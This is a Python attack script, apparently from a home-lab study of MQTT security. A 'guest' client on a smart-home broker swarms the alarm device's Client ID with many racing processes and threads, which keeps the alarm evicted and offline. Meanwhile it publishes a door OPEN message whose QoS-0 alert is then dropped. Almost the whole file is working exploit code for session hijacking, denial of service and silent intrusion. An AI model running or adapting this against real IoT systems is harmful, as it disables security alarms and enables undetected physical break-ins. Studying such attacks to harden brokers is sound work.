#!/usr/bin/env python3
"""
Attack 3/5: Client ID eviction + QoS-0 drop-while-offline (MQTT 3.1.1).

guest has no permissions on alarm-device's topics, but can still knock it
offline: MQTT lets any authenticated client claim a session identified by Client ID, and
the broker evicts whoever held it. With alarm-device offline, door-device's
door/alert (QoS 0) is simply dropped, never queued. Many processes x threads
race to reclaim ALARM_CLIENT_ID the instant alarm-device takes it
back, keeping it offline for the whole door-open window.

Precondition: alarm-device must already be ARMED by the real owner.

Preflight: one MQTT 3.1.1 CONNACK check before the swarm starts.

Run directly from this folder: uv run python3 silent_intrution.py
"""

import os
import signal
import sys
import threading
import time
from multiprocessing import Event, Process
from multiprocessing.synchronize import Event as EventType
from typing import Any

import paho.mqtt.client as mqtt

from attacks.attacks_utils import get_password, make_client, preflight

BROKER_IP = "192.168.0.16"
HOSTNAME = "pi5mqttserver.local"
PORT = 8883
USER = "guest"
CA_FILE = os.path.expanduser("~/mqtt-ca/ca.crt")
DOOR_TOPIC = "smarthome/door/position"

PROCESSES        = os.cpu_count() or 4  # OS processes: enough parallel racers to win the
WORKERS_PER_PROC = 4                    # reconnect latency race without self-contending over
                                         # the one Client ID only one of them can hold at a time
STATS_INTERVAL   = 5                    # seconds between per-process stats
PRE_ARM_CONFIRM_S = 1.5                 # settle time after first confirmed hold, before opening the door
PRE_ARM_TIMEOUT_S = 15
INTRUSION_SECONDS = 20

_DEFAULT_ALARM_CLIENT_ID = "esp32c6-alarm-58E6C5FA216C"  # observed MAC from a past session -- re-verify if the board was reflashed/swapped
_alarm_client_id_env = os.environ.get("ALARM_CLIENT_ID")
ALARM_CLIENT_ID = (_alarm_client_id_env or _DEFAULT_ALARM_CLIENT_ID).strip().strip("'\"")
ALARM_CLIENT_ID_SOURCE = "ALARM_CLIENT_ID env var" if _alarm_client_id_env else "hardcoded fallback (verify this is still correct!)"


def _hijack_worker(password: str, stop: EventType, any_holding: EventType, stats: dict[str, int]) -> None:
    """One hijacker: holds ALARM_CLIENT_ID, reconnects the instant it's
    evicted. reconnect_lock keeps a failed reconnect() from being retried
    concurrently by the on_disconnect callback and this same thread."""
    reconnect_lock = threading.Lock()

    def try_reclaim(client: mqtt.Client) -> None:
        if not reconnect_lock.acquire(blocking=False):
            return
        try:
            stats["attempts"] += 1
            try:
                client.reconnect()
            except Exception:
                stats["failed"] += 1
        finally:
            reconnect_lock.release()

    def on_connect(client: mqtt.Client, userdata: Any, flags: Any, reason_code: Any, properties: Any) -> None:
        if reason_code == 0:
            stats["ok"] += 1
            any_holding.set()

    def on_disconnect(client: mqtt.Client, userdata: Any, flags: Any, reason_code: Any, properties: Any) -> None:
        if stop.is_set():
            return
        stats["evictions"] += 1
        try_reclaim(client)  # fast path: react immediately, no added latency

    client = make_client(USER, password, ALARM_CLIENT_ID, CA_FILE)
    client.on_connect = on_connect
    client.on_disconnect = on_disconnect
    client.connect(HOSTNAME, PORT, keepalive=10)
    client.loop_start()

    while not stop.wait(timeout=0.2):
        if not client.is_connected():
            try_reclaim(client)
    try:
        client.loop_stop()
        client.disconnect()
    except Exception:
        pass

def _run_hijack(proc_index: int, password: str, stop: EventType, any_holding: EventType) -> None:
    """Run WORKERS_PER_PROC hijacker threads on one process."""
    signal.signal(signal.SIGINT, signal.SIG_IGN)  # Ctrl+C handled by main
    stats: list[dict[str, int]] = [dict(attempts=0, ok=0, failed=0, evictions=0) for _ in range(WORKERS_PER_PROC)]
    for s in stats:
        threading.Thread(target=_hijack_worker, args=(password, stop, any_holding, s), daemon=True).start()
    print(f"[proc {proc_index}] {WORKERS_PER_PROC} hijacker threads running.", file=sys.stderr, flush=True)
    while not stop.is_set():
        time.sleep(STATS_INTERVAL)
        a = sum(s["attempts"] for s in stats)
        ok = sum(s["ok"] for s in stats)
        ev = sum(s["evictions"] for s in stats)
        f = sum(s["failed"] for s in stats)
        print(f"[proc {proc_index}] reclaim_attempts={a} connects_ok={ok} "
              f"evictions_seen={ev} reconnect_failed={f}", file=sys.stderr, flush=True)

def run_door(password: str) -> None:
    client = make_client(USER, password, "", CA_FILE)  # empty id -> broker assigns, no clash with the hijackers
    state: dict[str, Any] = {"event": threading.Event(), "connected": False}

    def on_connect(c: mqtt.Client, userdata: Any, flags: Any, reason_code: Any, properties: Any) -> None:
        state["connected"] = reason_code == 0
        state["event"].set()

    client.on_connect = on_connect
    client.connect(HOSTNAME, PORT, keepalive=30)
    client.loop_start()
    if not state["event"].wait(timeout=5) or not state["connected"]:
        print("[door] guest connect failed")
        client.loop_stop()
        return

    print(f"[timeline] t={time.monotonic():.3f} publishing OPEN to {DOOR_TOPIC}")
    client.publish(DOOR_TOPIC, payload="OPEN", qos=1)

    for remaining in range(INTRUSION_SECONDS, 0, -5):
        print(f"[timeline] door open -- {remaining}s left in this window...")
        time.sleep(min(5, remaining))

    print(f"[timeline] t={time.monotonic():.3f} publishing CLOSED to {DOOR_TOPIC}")
    client.publish(DOOR_TOPIC, payload="CLOSED", qos=1)
    time.sleep(1)
    client.loop_stop()
    client.disconnect()

def main() -> None:
    password = get_password(USER)
    total = PROCESSES * WORKERS_PER_PROC

    print("=" * 50, file=sys.stderr, flush=True)
    print(f" Target        : {BROKER_IP} (connecting as {HOSTNAME})", file=sys.stderr, flush=True)
    print(f" ALARM_CLIENT_ID: {ALARM_CLIENT_ID} ({ALARM_CLIENT_ID_SOURCE})", file=sys.stderr, flush=True)
    print(f" Fan-out       : {PROCESSES} procs x {WORKERS_PER_PROC}/proc = {total} hijackers", file=sys.stderr, flush=True)
    print("=" * 50, file=sys.stderr, flush=True)

    if not preflight(HOSTNAME, PORT, USER, password, CA_FILE):
        print("[ABORT] Fix network / cert / credentials.", file=sys.stderr, flush=True)
        sys.exit(1)

    stop = Event()
    any_holding = Event()
    procs = [Process(target=_run_hijack, args=(i, password, stop, any_holding)) for i in range(PROCESSES)]
    for p in procs:
        p.start()
    print(f"[active] {PROCESSES} processes up ({total} hijackers total).", file=sys.stderr, flush=True)

    try:
        print(f"[pre-arm] waiting for at least one hijacker to confirm holding '{ALARM_CLIENT_ID}'...", file=sys.stderr, flush=True)
        if not any_holding.wait(timeout=PRE_ARM_TIMEOUT_S):
            print("[pre-arm] FAILED -- no hijacker ever connected. Aborting WITHOUT opening the door.", file=sys.stderr, flush=True)
        else:
            time.sleep(PRE_ARM_CONFIRM_S)
            print("[pre-arm] confirmed. Proceeding.", file=sys.stderr, flush=True)
            run_door(password)
    except KeyboardInterrupt:
        print("\n[!] Stopping...", file=sys.stderr, flush=True)
    finally:
        stop.set()
        for p in procs:
            p.join(timeout=10)
            if p.is_alive():
                p.terminate()

if __name__ == "__main__":
    main()
